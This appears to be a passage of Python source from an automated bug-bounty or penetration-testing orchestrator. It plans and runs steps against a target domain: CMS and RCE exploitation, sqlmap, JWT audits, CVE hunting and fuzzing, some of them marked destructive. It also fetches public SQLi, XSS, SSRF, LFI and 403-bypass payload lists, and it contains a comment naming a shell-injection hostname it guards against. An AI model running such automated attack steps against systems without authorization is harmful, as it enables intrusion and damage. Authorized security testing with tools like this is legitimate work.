        cve_reason = "The tech stack includes high-risk or AI-platform components worth CVE correlation."
        if signals["legacy_drupal_versions"]:
            cve_reason = (
                f"Legacy Drupal detected ({', '.join(signals['legacy_drupal_versions'])}) "
                "— validate CMS RCE paths and historical CVEs first."
            )
        elif signals["legacy_php_versions"]:
            cve_reason = (
                f"Legacy PHP detected ({', '.join(signals['legacy_php_versions'])}) "
                "— prioritize legacy stack CVE review before low-yield checks."
            )
        add("cve_hunt", cve_reason)

    if signals["cms_surface"] or signals["legacy_drupal_versions"]:
        cms_reason = f"CMS stack detected: {', '.join(signals['cms_surface'])}."
        if signals["legacy_drupal_versions"]:
            cms_reason = (
                f"Legacy Drupal detected ({', '.join(signals['legacy_drupal_versions'])}) "
                "— run Drupal exploit validation before generic web checks."
            )
        add("cms_exploit", cms_reason, destructive=True)

    if signals["rce_surface"]:
        add("rce_scan", f"RCE-prone stack detected: {', '.join(signals['rce_surface'])}.", destructive=True)

    if signals["sqli_hits"] > 0:
        add("sqlmap", f"SQLi signals already fired ({signals['sqli_hits']}) — deepen sqlmap on sibling parameters.", destructive=True)
    elif signals["parameterized_urls"] > 0:
        add("sqlmap", "Parameterized endpoints are available for confirmatory SQLi testing.", destructive=True)

    if not quick and (signals["critical_hosts"] > 0 or signals["ai_surface"]):
        add("zero_day", "Deeper custom fuzzing is reserved for opted-in autonomous runs.", destructive=True)

    plan.sort(key=lambda item: (-item.get("priority", 0), item["step"]))
    return signals, plan[:max(1, max_steps)]


def _render_autonomous_summary(domain: str, signals: dict, plan: list[dict]) -> str:
    techs = ", ".join(signals.get("tech_clusters", [])[:8]) or "none"
    versions = ", ".join(signals.get("version_hints", [])[:8]) or "none"
    ai_surface = ", ".join(signals.get("ai_surface", [])) or "none"
    checks = "; ".join(signals.get("priority_checks", [])[:6]) or "none"
    plan_lines = [
        f"- {item['step']} (p={item.get('priority', 0)}): {item['reason']}"
        for item in plan
    ] or ["- none"]
    return (
        f"Target: {domain}\n"
        f"Live hosts: {signals.get('live_hosts', 0)}\n"
        f"Critical hosts: {signals.get('critical_hosts', 0)}\n"
        f"High hosts: {signals.get('high_hosts', 0)}\n"
        f"Parameterized URLs: {signals.get('parameterized_urls', 0)}\n"
        f"API endpoints: {signals.get('api_endpoints', 0)}\n"
        f"OpenAPI specs: {signals.get('openapi_specs', 0)} | Public ops: {signals.get('openapi_public_ops', 0)} | Unauth findings: {signals.get('openapi_unauth_findings', 0)}\n"
        f"GraphQL endpoints: {signals.get('graphql_endpoints', 0)}\n"
        f"JS files: {signals.get('js_files', 0)}\n"
        f"401s: {signals.get('status_401', 0)} | 403s: {signals.get('status_403', 0)} | 429s: {signals.get('status_429', 0)}\n"
        f"IDOR candidates: {signals.get('idor_candidates', 0)} | Unauth API hits: {signals.get('unauth_api_hits', 0)} | SQLi hits: {signals.get('sqli_hits', 0)}\n"
        f"Verified sensitive paths: {signals.get('verified_sensitive', 0)} | Propagated exposure hits: {signals.get('propagated_exposure_hits', 0)}\n"
        f"Tech clusters: {techs}\n"
        f"Version hints: {versions}\n"
        f"AI / agent surface: {ai_surface}\n"
        f"Priority checks: {checks}\n"
        "Planned steps:\n" + "\n".join(plan_lines)
    )


def _run_autonomous_step(
    domain: str,
    step: str,
    *,
    quick: bool,
    full: bool,
    batch_size: int,
    skip_items: set[str],
    result: dict,
    completed: set[str],
    allow_destructive: bool = False,
) -> bool:
    """Execute one autonomous step in the chosen priority order."""
    del batch_size  # reserved for future step-specific tuning

    if step == "scan":
        ok = run_vuln_scan(
            domain,
            quick=quick,
            skip_items=skip_items,
            full=full,
            allow_destructive=allow_destructive,
        )
        result["scan"] = ok
    elif step == "js_analysis":
        ok = run_js_analysis(domain)
        result["js_analysis"] = ok
    elif step == "secret_hunt":
        ok = run_secret_hunt(domain)
        result["secret_hunt"] = ok
    elif step == "param_discovery":
        ok = run_param_discovery(domain)
        result["param_discovery"] = ok
    elif step == "api_fuzz":
        ok = False if quick else run_api_fuzz(domain)
        result["api_fuzz"] = ok
    elif step == "cors":
        ok = run_cors_check(domain)
        result["cors"] = ok
    elif step == "cms_exploit":
        ok = run_cms_exploit(domain, allow_destructive=allow_destructive)
        result["cms_exploit"] = ok
    elif step == "rce_scan":
        ok = run_rce_scan(domain, allow_destructive=allow_destructive)
        result["rce_scan"] = ok
    elif step == "sqlmap":
        ok = run_sqlmap_targeted(domain)
        result["sqlmap"] = ok
    elif step == "jwt_audit":
        ok = run_jwt_audit(domain)
        result["jwt_audit"] = ok
    elif step == "cve_hunt":
        ok = run_cve_hunt(domain)
    elif step == "zero_day":
        log("warn", "Zero-day fuzzer — results require manual verification")
        ok = run_fuzzer(domain, deep=not quick)
    else:
        log("warn", f"Autonomous step not implemented: {step}")
        return False

    if ok:
        completed.add(step)
        if step in {"scan", "js_analysis", "param_discovery"}:
            _consume_api_discovery(domain, step)
    # A producer can promote fresh valid input while another API subtool fails.
    # Invalidate dependent completion regardless of the aggregate phase result;
    # otherwise a prior successful scan can hide the newly added attack surface.
    if step == "api_fuzz":
        pending = _api_pending_consumers(domain)
        completed.difference_update(pending)
        for dependent in pending:
            result[dependent] = False
    result["success"] = result.get("success", True) and ok
    return ok


def run_autonomous_hunt(
    domain: str,
    quick: bool = False,
    full: bool = False,
    resume: bool = False,
    resume_session_id: str | None = None,
    batch_size: int = 10,
    max_steps: int = DEFAULT_AUTONOMOUS_STEPS,
    allow_destructive: bool = False,
    skip_items: set[str] | None = None,
    time_left_hours: float = 2.0,
    scope_lock: bool = False,
    max_urls: int = 0,
    initial_coverage: list[dict[str, str]] | None = None,
) -> dict:
    skip_items = skip_items or set()
    _reset_degraded()
    for gap in initial_coverage or []:
        _mark_degraded(gap["tool"], gap["reason"])
    # Match synchronous per-target readiness tracking without inheriting a
    # previous target's in-memory failures.
    try:
        for gap in check_tool_readiness():
            _mark_degraded(gap["tool"], gap["reason"])
    except Exception:
        pass
    if resume:
        session_id, recon_dir = _activate_recon_session(
            domain,
            requested_session_id=resume_session_id or "latest",
            create=False,
        )
        if not recon_dir:
            log("err", f"No recon session found for {domain} to resume")
            return {
                "domain": domain,
                "success": False,
                "assessment_status": "inconclusive",
                "autonomous": True,
                "reports": 0,
            }
        log("info", f"Resuming recon session: {session_id or 'legacy'} → {recon_dir}")
    else:
        session_id, recon_dir = _activate_recon_session(domain, create=True)
        log("info", f"Recon session: {session_id} → {recon_dir}")
    session = _load_autonomous_session(
        domain,
        quick=quick,
        allow_destructive=allow_destructive,
        max_steps=max_steps,
        resume=resume,
        session_id=session_id,
    )
    if not resume and os.path.isfile(session["session_file"]):
        log("info", "Fresh autonomous run: ignoring prior session progress (use --resume to reuse completed steps)")
    result = {
        "domain": domain,
        "success": True,
        "autonomous": True,
        "autonomous_session": session["session_file"],
        "session_id": session_id,
        "recon_dir": recon_dir,
        "findings_dir": _resolve_findings_dir(domain, session_id=session_id, create=True),
        "report_dir": _resolve_reports_dir(domain, session_id=session_id, create=True),
        "reports": 0,
    }

    completed = set(session.get("completed_steps", []))
    attempted = set(session.get("attempted_steps", []))
    for step, key in (
        ("recon", "recon"),
        ("scan", "scan"),
        ("js_analysis", "js_analysis"),
        ("secret_hunt", "secret_hunt"),
        ("param_discovery", "param_discovery"),
        ("api_fuzz", "api_fuzz"),
        ("cors", "cors"),
        ("cms_exploit", "cms_exploit"),
        ("rce_scan", "rce_scan"),
        ("sqlmap", "sqlmap"),
        ("jwt_audit", "jwt_audit"),
    ):
        result[key] = step in completed
    result["phase_requested"] = {step: True for step in completed}
    result["phase_requested"]["recon"] = not skip_has(skip_items, "recon") or "recon" in completed

    if "recon" not in completed and skip_has(skip_items, "recon"):
        log("warn", f"Skipping recon for {domain} (--skip recon)")
    elif "recon" not in completed:
        log("phase", f"AUTONOMOUS RECON: {domain}")
        recon_ok = run_recon(
            domain,
            quick=quick,
            full=full,
            batch_size=batch_size,
            resume=resume,
            session_id=session_id,
            scope_lock=scope_lock,
            max_urls=max_urls,
        )
        result["recon"] = recon_ok
        result["success"] = result["success"] and recon_ok
        if recon_ok:
            completed.add("recon")
        findings_dir = _resolve_findings_dir(domain, session_id=session_id, create=True)
        if not recon_ok:
            _mark_degraded("recon", "recon failed — downstream phases not started")
            result["assessment_status"] = "inconclusive"
            phase_manifest.record_phase(findings_dir, "RECON", exit_code=1)
            _finalize_assessment(result, findings_dir)
            session["completed_steps"] = sorted(completed)
            session["attempted_steps"] = sorted(attempted)
            session["last_result"] = result
            _save_autonomous_session(session)
            return result
        if _brain and _brain.enabled and os.path.isdir(recon_dir):
            log("info", "Brain: autonomous post-recon hook...")
            _brain.post_recon_hook(recon_dir, findings_dir)
        session["completed_steps"] = sorted(completed)
        _save_autonomous_session(session)

    recon_dir = _resolve_recon_dir(domain, session_id=session_id)
    if scope_lock:
        try:
            # Resumed legacy recon may predate allow.txt. Rebind exact scope
            # before any discovery/crawler consumer can reuse its URL lists.
            _restrict_session_scope(domain, recon_dir)
        except (OSError, ValueError) as exc:
            _mark_degraded("scope", f"exact-scope authority unavailable: {exc}")
            result["success"] = False
            _finalize_assessment(result, result["findings_dir"])
            session["completed_steps"] = sorted(completed)
            session["attempted_steps"] = sorted(attempted)
            session["last_result"] = result
            _save_autonomous_session(session)
            return result
    recon_httpx = os.path.join(recon_dir, "live", "httpx_full.txt")
    if _file_nonempty(recon_httpx):
        log("info", "Refreshing tech-CVE prioritization from latest recon artifacts...")
        run_prioritize(domain)

    executable_steps = {
        "scan", "js_analysis", "secret_hunt", "param_discovery",
        "api_fuzz", "cors", "cms_exploit", "rce_scan",
        "sqlmap", "jwt_audit", "cve_hunt", "zero_day",
    }
    plan_logged = False
    last_logged_plan: list[str] = []
    executed_steps: list[str] = []
    plan: list[dict] = []
    signals: dict = {}
    # audit-fix (finding 6): a step that returns falsy lands in `attempted` but
    # not `completed`; the old `planning_completed = completed | attempted`
    # excluded it from every later plan, so a single transient blip permanently
    # zeroed that step's coverage with no marker. Track per-step failure counts
    # and only exclude a step once it has exhausted MAX_STEP_RETRIES; emit a
    # degraded marker when it does, so the loss is visible in coverage.json.
    MAX_STEP_RETRIES = 2
    failed_counts: dict[str, int] = {}

    for _ in range(max(1, max_steps)):
        _retry_exhausted = {s for s, n in failed_counts.items() if n >= MAX_STEP_RETRIES}
        planning_completed = completed | _retry_exhausted
        signals, plan = _build_autonomous_plan(
            domain,
            quick=quick,
            allow_destructive=allow_destructive,
            max_steps=max_steps,
            completed_steps=planning_completed,
        )
        if skip_items:
            planned_before = len(plan)
            plan = [item for item in plan if not skip_has(skip_items, item["step"])]
            skipped_planned = planned_before - len(plan)
            if skipped_planned:
                log("info", f"Autonomous planner removed {skipped_planned} skipped step(s) from the plan")

        session["signals"] = signals
        session["last_plan"] = plan
        result["autonomous_plan"] = [item["step"] for item in plan]
        current_plan_steps = [item["step"] for item in plan]

        if not plan_logged:
            if plan:
                log("info", "Autonomous plan:")
                for item in plan:
                    danger = " [destructive]" if item.get("destructive") else ""
                    log("info", f"  - {item['step']}{danger}: {item['reason']}")
                _log_best_validation_targets(recon_dir, limit=10)
            else:
                log("info", "Autonomous planner found no unfinished steps worth running.")
            plan_logged = True
            last_logged_plan = current_plan_steps
        elif current_plan_steps != last_logged_plan:
            log("info", "Autonomous plan updated from fresh findings:")
            for item in plan[:6]:
                danger = " [destructive]" if item.get("destructive") else ""
                log("info", f"  - {item['step']}{danger}: {item['reason']}")
            last_logged_plan = current_plan_steps

        next_item = next((item for item in plan if item["step"] in executable_steps), None)
        if not next_item:
            break

        step = next_item["step"]
        attempted.add(step)
        result["phase_requested"][step] = True
        executed_steps.append(step)
        danger = " [destructive]" if next_item.get("destructive") else ""
        log("phase", f"AUTONOMOUS STEP: {step}{danger}")
        log("info", f"Reason: {next_item['reason']}")
        # audit-fix (finding 7): one raising step must NOT abort the whole plan
        # and skip report generation. Guard the call so a crashing tool degrades
        # to a skipped step; the loop continues and the report is still reached.
        try:
            _step_ok = _run_autonomous_step(
                domain,
                step,
                quick=quick,
                full=full,
                batch_size=batch_size,
                skip_items=skip_items,
                result=result,
                completed=completed,
                allow_destructive=allow_destructive,
            )
        except Exception as exc:  # noqa: BLE001 — one tool crash must not abort the plan/report
            log("err", f"Autonomous step '{step}' raised and was skipped: {exc}")
            result[step] = False
            result["success"] = False
            _step_ok = False
        # audit-fix (finding 6): count failures and, once a step exhausts its
        # retries without completing, surface the wholesale coverage loss.
        if not _step_ok and step not in completed:
            failed_counts[step] = failed_counts.get(step, 0) + 1
            if failed_counts[step] >= MAX_STEP_RETRIES:
                _mark_degraded(step, f"autonomous step '{step}' failed "
                                     f"{failed_counts[step]}x; coverage incomplete")
        try:
            _update_target_state_from_artifacts(domain, session_id=session_id)
        except Exception as exc:  # noqa: BLE001 — artifact propagation must not abort the loop
            log("warn", f"Artifact-state propagation for '{step}' failed: {exc}")
        if resume:
            session["completed_steps"] = sorted(completed | _collect_completed_steps(domain, session_id=session_id))
        else:
            session["completed_steps"] = sorted(completed)
        session["attempted_steps"] = sorted(attempted)
        session["last_result"] = result
        _save_autonomous_session(session)

    if executed_steps:
        findings_dir = _resolve_findings_dir(domain, session_id=session_id, create=True)
        if _brain and _brain.enabled and os.path.isdir(findings_dir):
            log("info", "Brain: autonomous post-scan hook (triage + exploit + report)...")
            _brain.post_scan_hook(findings_dir, recon_dir)

    # Also finalize no-op resumes: persisted coverage still determines the
    # outcome when the planner has no new steps to execute.
    pending = _api_pending_consumers(domain)
    if pending:
        _mark_degraded("api_discovery", "newly discovered inputs still require "
                       + ", ".join(sorted(pending)) + " within the autonomous budget")
    _finalize_assessment(result, result["findings_dir"])
    if executed_steps and not skip_has(skip_items, "reports"):
        result["reports"] = generate_reports(domain)
        # Report/authz subprocesses can add manifest failures or late gaps.
        _finalize_assessment(result, result["findings_dir"])

    if resume:
        session["completed_steps"] = sorted(completed | _collect_completed_steps(domain, session_id=session_id))
    else:
        session["completed_steps"] = sorted(completed)
    session["attempted_steps"] = sorted(attempted)
    session["last_result"] = result

    if _brain and _brain.enabled and plan:
        summary = _render_autonomous_summary(domain, signals, plan)
        brain_next = _brain.next_action("autonomous", summary, time_left_hours)
        session["brain_next_action"] = brain_next

    _save_autonomous_session(session)
    result["autonomous_session"] = session["session_file"]
    result["autonomous_plan"] = [item["step"] for item in plan]
    return result


# ── Wordlist setup ─────────────────────────────────────────────────────────────
# P2 — HTTP-error / HTML bodies that a naive `curl` (no -f) saved to disk AS the wordlist.
# The 14-byte "404: Not Found" blobs that were committed are exactly this class. NOTE these
# must be specific enough NOT to match legitimate payloads — XSS payload lists routinely
# contain '<script>', '<html'-like tags, so we do NOT reject on a leading '<' or bare tags;
# the min_lines guard alone kills the 1-line '404: Not Found' body.
_WORDLIST_ERROR_SIGNATURES = (
    "404: not found", "rate limit exceeded", "<!doctype html", "moved permanently",
    "temporarily unavailable", "502 bad gateway", "503 service", "access denied",
)

# Payload lists whose silent corruption zeroes a whole vuln class — treated as REQUIRED
# (a missing/invalid one is a visible coverage failure, not a warning).
_REQUIRED_WORDLISTS = frozenset({
    "sqli-payloads.txt", "xss-payloads.txt", "ssrf-payloads.txt",
    "redirect-payloads.txt", "lfi-payloads.txt", "jwt-secrets.txt",
})


def _wordlist_content_valid(path: str, min_bytes: int = 64, min_lines: int = 5) -> bool:
    """True only if the file is a plausible wordlist, not an HTTP-error / HTML page.

    Rejects the committed '404: Not Found' bodies, HTML pages (first non-space byte '<'),
    known error signatures, and anything too small. Shared by the downloader's post-fetch
    validation and by check_tool_readiness so a corrupt list is surfaced at every run."""
    try:
        if not os.path.isfile(path) or os.path.getsize(path) < min_bytes:
            return False
        with open(path, encoding="utf-8", errors="replace") as fh:
            head = fh.read(4096)
        low = head.lower()
        if any(sig in low for sig in _WORDLIST_ERROR_SIGNATURES):
            return False
        with open(path, encoding="utf-8", errors="replace") as fh:
            lines = sum(1 for ln in fh if ln.strip())
        return lines >= min_lines
    except OSError:
        return False


def _download_validated_wordlist(name: str, url: str, *, min_bytes: int = 64,
                                 min_lines: int = 5, required: bool = False) -> bool:
    """Download to a TEMP path, VALIDATE, then ``os.replace`` atomically.

    Fail-closed: keep ``-f`` so curl rejects HTTP errors; on any failure the temp file is
    removed and the existing file is left UNTOUCHED (an invalid list never overwrites a
    good one). Returns True only when a validated file became the real file."""
    filepath = os.path.join(WORDLIST_DIR, name)
    tmp = filepath + ".tmp"

    def _rm_tmp():
        try:
            if os.path.exists(tmp):
                os.remove(tmp)
        except OSError:
            pass

    ok, _ = run_cmd(
        f'curl -fsSL --retry 3 --retry-delay 2 --max-time 60 -o "{tmp}" "{url}"',
        timeout=90)
    if not ok or not _wordlist_content_valid(tmp, min_bytes, min_lines):
        _rm_tmp()
        return False
    try:
        os.replace(tmp, filepath)    # atomic — only a validated file becomes the real one
    except OSError:
        _rm_tmp()
        return False
    return True


def setup_wordlists() -> list[str]:
    """Download/refresh all wordlists. Returns the list of REQUIRED wordlists that are
    still missing/invalid afterwards (empty == all good) so callers can fail closed."""
    os.makedirs(WORDLIST_DIR, exist_ok=True)
    wordlists = {
        # ── Directory discovery ─────────────────────────────────────────────
        "common.txt":               "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt",
        "raft-medium-dirs.txt":     "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/raft-medium-directories.txt",
        "api-endpoints.txt":        "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/api/api-endpoints.txt",
        "api-words.txt":            "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/api/api-seen-in-wild.txt",
        "params.txt":               "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/burp-parameter-names.txt",
        "subdomains-top1m.txt":     "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/DNS/subdomains-top1million-5000.txt",
        # ── Vulnerability payloads — SecLists, pinned to the 2024.3 release tag ─
        # (master is fragile — a moved/renamed path is exactly what 404'd these before).
        "lfi-payloads.txt":         "https://raw.githubusercontent.com/danielmiessler/SecLists/2024.3/Fuzzing/LFI/LFI-Jhaddix.txt",
        "sqli-payloads.txt":        "https://raw.githubusercontent.com/danielmiessler/SecLists/2024.3/Fuzzing/SQLi/Generic-SQLi.txt",
        "xss-payloads.txt":         "https://raw.githubusercontent.com/danielmiessler/SecLists/2024.3/Fuzzing/XSS/XSS-Jhaddix.txt",
        "redirect-payloads.txt":    "https://raw.githubusercontent.com/cujanovic/Open-Redirect-Payloads/master/Open-Redirect-payloads.txt",
        "jwt-secrets.txt":          "https://raw.githubusercontent.com/wallarm/jwt-secrets/master/jwt.secrets.list",
        "ssrf-payloads.txt":        "https://raw.githubusercontent.com/cujanovic/SSRF-Testing/master/cloud-metadata.txt",
        # ── Web-Fuzzing-Box (gh0stkey) — higher coverage ────────────────────
        "sqli_params.txt":          "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/Sql_Injection/Sql_Params.txt",
        "sqli_payloads.txt":        "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/Sql_Injection/Sql_Payload.txt",
        "xss_all.txt":              "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/Xss/All.txt",
        "lfi.txt":                  "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/File_Include/Lfi.txt",
        "traversal_deep.txt":       "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/Traversal_Directory/Deep_Traversal.txt",
        "traversal_exotic.txt":     "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/Traversal_Directory/Traversals_8_Deep_Exotic_Encoding.txt",
        "open_redirect_params.txt": "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/Open_Redirect/Url_Redirect_Params.txt",
        "bypass_403_chars.txt":     "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/Api_Bypass/Bypass_Endpoint_Characters.txt",
        "bypass_403_headers.txt":   "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Vuln/Api_Bypass/Bypass_Endpoint_Headers.txt",
        # ── Wooyun historical vuln paths (high hit-rate on Asian gov/enterprise) ─
        "wooyun_dir.txt":           "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Dir/Wooyun/Dir.txt",
        "wooyun_jsp.txt":           "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Dir/Wooyun/Jsp.txt",
        "wooyun_php.txt":           "https://raw.githubusercontent.com/gh0stkey/Web-Fuzzing-Box/main/Dir/Wooyun/Php.txt",
    }
    failed_optional: list[str] = []
    for name, url in wordlists.items():
        filepath = os.path.join(WORDLIST_DIR, name)
        req = name in _REQUIRED_WORDLISTS
        # Skip only when the PRESENT file is content-valid — a committed '404: Not Found'
        # blob (>100 bytes or not) must be detected and re-fetched, not trusted by size.
        if os.path.exists(filepath):
            if req:
                if _wordlist_content_valid(filepath):
                    log("ok", f"Wordlist valid: {name}")
                    continue
                log("warn", f"Wordlist {name} present but INVALID (404/HTML/too-small) — re-fetching")
            elif os.path.getsize(filepath) > 100:
                log("ok", f"Wordlist exists: {name}")
                continue
        log("info", f"Downloading {name}...")
        if _download_validated_wordlist(name, url, required=req):
            lines = sum(1 for ln in open(filepath, encoding="utf-8", errors="replace") if ln.strip())
            log("ok", f"Downloaded {name} ({lines} entries)")
        elif not req:
            log("err", f"Failed/invalid: {name}")
            failed_optional.append(name)
        else:
            log("err", f"Failed/invalid REQUIRED wordlist: {name}")

    # A required list is a FAILURE if it is still missing or invalid on disk. Because the
    # regenerated files ship in-repo, this only fires when a payload list is truly broken.
    still_bad = sorted(n for n in _REQUIRED_WORDLISTS
                       if not _wordlist_content_valid(os.path.join(WORDLIST_DIR, n)))
    if still_bad:
        log("crit", f"REQUIRED wordlists invalid/missing: {', '.join(still_bad)} — "
                    f"payload coverage is degraded; fix before scanning.")
    elif failed_optional:
        log("warn", f"Wordlists ready ({len(failed_optional)} optional missing): {WORDLIST_DIR}")
    else:
        log("ok", f"Wordlists ready: {WORDLIST_DIR}")
    return still_bad


# ── Target selection ───────────────────────────────────────────────────────────
def select_targets(top_n: int = 10) -> list:
    log("info", "Running target selector...")
    script = os.path.join(SCRIPT_DIR, "targets.py")
    ok, output = run_cmd(f'python3 "{script}" --top {top_n}', timeout=60)
    print(output)
    if not ok:
        log("err", "Target selection failed")
        return []
    targets_file = os.path.join(TARGETS_DIR, "selected_targets.json")
    if os.path.exists(targets_file):
        with open(targets_file) as f:
            data = json.load(f)
        return data.get("targets", [])
    return []


# ── Core pipeline steps ────────────────────────────────────────────────────────
def _is_safe_target(s: str) -> bool:
    """Return True only for a valid FQDN, IP, CIDR, host:port, or ASN."""
    if not isinstance(s, str) or not s or s != s.strip():
        return False
    if re.fullmatch(r"(?i)(?:as|asn:)\d+", s):
        return True
    if "/" in s:
        try:
            ipaddress.ip_network(s, strict=False)
            return True
        except ValueError:
            return False
    try:
        ipaddress.ip_address(s)
        return True
    except ValueError:
        pass
    if re.fullmatch(r"[0-9.]+", s):
        return False

    host = s
    if s.count(":") == 1:
        maybe_host, maybe_port = s.rsplit(":", 1)
        if not maybe_port.isdigit() or not 1 <= int(maybe_port) <= 65535:
            return False
        host = maybe_host
        try:
            ipaddress.ip_address(host)
            return True
        except ValueError:
            pass
    if re.fullmatch(r"[0-9.]+", host):
        return False
    if len(host) > 253 or host.endswith("."):
        return False
    labels = host.split(".")
    return bool(labels) and all(
        1 <= len(label) <= 63
        and re.fullmatch(r"[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?", label)
        for label in labels
    )


def _read_targets_file(path: str) -> list[str]:
    """Read a host-list file → normalized, deduped hostnames.

    Strips scheme (http/https), any path/query, surrounding whitespace; drops
    blank lines and #-comments; lower-cases; preserves first-seen order. Backs
    --targets-file (multi-host scope-lock) so an explicit authorized host list
    can be scanned without subdomain enumeration.
    """
    hosts: list[str] = []
    seen: set[str] = set()
    with open(path, encoding="utf-8", errors="replace") as fh:
        for line in fh:
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            s = re.sub(r"^https?://", "", s, flags=re.IGNORECASE)   # strip scheme
            s = s.split("/")[0].split("?")[0].strip().rstrip(".").lower()  # strip path/query
            # Accept ONLY a plain hostname[:port] — a crafted host like
            # `x.$(cmd).com` must never reach a shell command / filename. (Codex HIGH)
            if not re.fullmatch(r"[a-z0-9]([a-z0-9.-]{0,253}[a-z0-9])?(:\d{1,5})?", s):
                continue
            if s and s not in seen:
                seen.add(s)
                hosts.append(s)
    return hosts


def _derive_targets_label(hosts: list[str]) -> str:
    """Most-common registrable apex (last two labels) across hosts — used for
    session naming when --targets-file is given without an explicit --target."""
    from collections import Counter
    apexes: "Counter[str]" = Counter()
    for h in hosts:
        parts = h.split(":")[0].split(".")   # drop any :port before taking the apex
        apexes[".".join(parts[-2:]) if len(parts) >= 2 else parts[0]] += 1
    label = apexes.most_common(1)[0][0] if apexes else "targets"
    # The label becomes a filename that is later shelled — keep it to safe chars.
    return re.sub(r"[^a-z0-9.-]", "", label) or "targets"


def run_recon(
    domain: str,
    quick: bool = False,
    full: bool = False,
    batch_size: int = 10,
    resume: bool = False,
    session_id: str | None = None,
    scope_lock: bool = False,
    max_urls: int = 0,
    targets_file: str | None = None,
) -> bool:
    if not _is_safe_target(domain):
        log("err", f"Invalid or unsafe recon target: {domain!r}")
        return False
    if resume:
        active_session_id, recon_dir = _activate_recon_session(
            domain,
            requested_session_id=session_id or "latest",
            create=False,
        )
        if not recon_dir:
            log("err", f"No recon session found for {domain} to resume")
            return False
    else:
        active_session_id, recon_dir = _activate_recon_session(
            domain,
            requested_session_id=session_id,
            create=True,
        )
    resume_flag = "--resume" if resume else ""
    if resume:
        log("phase", f"RECON (RESUME): {domain} [{active_session_id or 'legacy'}] — skipping completed phases")
    else:
        log("phase", f"RECON: {domain} (batch={batch_size}) [{active_session_id}]")
    log("info", f"Recon output dir: {recon_dir}")
    # Bind the new session before the first subprocess, not after recon returns:
    # otherwise its manifest row is lost or attributed to a previous target.
    global _LAST_FINDINGS_DIR
    _LAST_FINDINGS_DIR = _resolve_findings_dir(
        domain, session_id=active_session_id, create=True)
    script     = os.path.join(SCRIPT_DIR, "recon.sh")
    quick_flag = "--quick" if quick else ""
    adaptive_env = _shell_env_prefix(_adaptive_runtime_overrides(domain))
    os.makedirs(recon_dir, exist_ok=True)

    # Scale recon timeout based on previously resolved host count (if resuming)
    # or fall back to RECON_TIMEOUT default. Formula: 2h + 1s per resolved host,
    # capped at RECON_TIMEOUT_MAX. This prevents gov.in-class targets (29k hosts)
    # from hitting a 1h hard kill before httpx_full.txt is produced.
    _resolved_file = os.path.join(recon_dir, "subdomains", "resolved.txt")
    _prev_resolved = sum(1 for _ in open(_resolved_file) if _.strip()) if os.path.isfile(_resolved_file) else 0
    _dynamic_timeout = min(RECON_TIMEOUT + _prev_resolved, RECON_TIMEOUT_MAX)
    if _prev_resolved > 1000:
        log("info", f"Large target: {_prev_resolved} resolved hosts — recon timeout scaled to {_dynamic_timeout}s ({_dynamic_timeout//3600}h {(_dynamic_timeout%3600)//60}m)")

    if _brain and _brain.enabled:
        _brain.phase_start("RECON", f"target={domain} batch={batch_size} session={active_session_id or 'legacy'}")
    # Detect target type and pass to recon.sh
    _target_type = detect_target_type(domain)
    if _target_type in ("ip", "cidr"):
        scope_lock = True  # IPs/CIDRs never need subdomain enum
        log("info", f"Target type: {_target_type.upper()} — subdomain enum skipped")
        if _target_type == "cidr":
            # recon.sh receives the RAW CIDR string (below) and enumerates the
            # full range, so the log must report the TRUE host count — not the
            # 254-cap of expand_cidr(), which would badly understate a /23 or
            # /16. (expand_cidr's cap only bites a hypothetical future caller
            # that scopes work off its return value.)
            try:
                _net = ipaddress.ip_network(domain, strict=False)
                if _net.version == 4 and _net.prefixlen < 31:
                    _total = _net.num_addresses - 2
                else:
                    _total = _net.num_addresses
            except ValueError:
                _total = len(expand_cidr(domain))
            log("info", f"CIDR {domain} → {_total} host(s) to scan")

    # Always PIN TARGETS_FILE for the child process: empty when unused, so an
    # INHERITED TARGETS_FILE env var can't hijack the normal --target / IP / CIDR
    # scope-lock paths (recon.sh checks it before CIDR). (Codex MEDIUM)
    _targets_env = "TARGETS_FILE= "
    if targets_file:
        scope_lock = True  # an explicit host list is, by definition, scope-locked
        try:
            _n_hosts = sum(1 for _l in open(targets_file)
                           if _l.strip() and not _l.lstrip().startswith("#"))
        except OSError:
            _n_hosts = 0
        # Quote the path so a crafted value can't inject shell. (Codex HIGH)
        _targets_env = f"TARGETS_FILE={shlex.quote(targets_file)} "
        log("info", f"Host-list scope-lock: {_n_hosts} host(s) from "
                    f"{os.path.basename(targets_file)} — subdomain enum skipped")
    _scope_env  = "SCOPE_LOCK=1 " if scope_lock else ""
    _type_env   = f'TARGET_TYPE="{_target_type}" '
    _maxurl_env = f"MAX_URLS={max_urls} " if max_urls > 0 else "MAX_URLS=0 "
    _full_env   = "FULL_RECON=1 " if full else "FULL_RECON=0 "
    if scope_lock and _target_type == "domain":
        log("info", f"Scope-lock ON — subdomain enum skipped, testing {domain} only")
    if max_urls > 0:
        log("info", f"URL cap: {max_urls} URLs max (priority-ordered)")
    # Clear any stale .recon_truncated sentinel from a PRIOR truncated run before
    # this fresh recon run. Otherwise it is sticky (only ever written, never
    # removed) and forces recon to re-run on every resume even after a clean
    # completion — _collect_completed_steps gates recon-complete on its absence.
    # If THIS run truncates again, the watchdog re-writes it.
    try:
        os.remove(os.path.join(recon_dir, ".recon_truncated"))
    except OSError:
        pass
